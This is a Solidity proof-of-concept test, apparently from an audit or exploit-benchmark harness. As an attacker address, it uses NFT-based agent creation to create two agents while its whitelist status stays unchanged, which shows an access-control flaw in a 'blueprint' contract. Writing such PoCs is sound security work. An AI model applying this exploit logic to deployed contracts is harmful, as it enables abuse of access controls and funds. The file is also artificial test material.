// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        MockERC721 nft = new MockERC721();

        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
        blueprint.addWhitelistAddress(attacker);

        bytes32 p1 = bytes32(uint256(0x1001));
        bytes32 p2 = bytes32(uint256(0x1002));

        vm.startPrank(attacker);

        bool ok = _bypass(
            "whitelistedUserCreatesAgentViaNFT",
            address(blueprint),
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                p1,
                "proposal",
                address(0),
                "url",
                1
            )
        );
        assertTrue(ok, "bypass failed");

        bytes32 req2 = blueprint.createAgentWithNFT(p2, "proposal", address(0), "url", 2);
        vm.stopPrank();

        assertTrue(req2 != bytes32(0), "second agent not created");
        assertEq(uint256(blueprint.whitelistUsers(attacker)), 1, "whitelist status changed");
        assertEq(uint256(blueprint.nftTokenIdMap(1)), 2, "token 1 not used");
        assertEq(uint256(blueprint.nftTokenIdMap(2)), 2, "token 2 not used");
    }
}
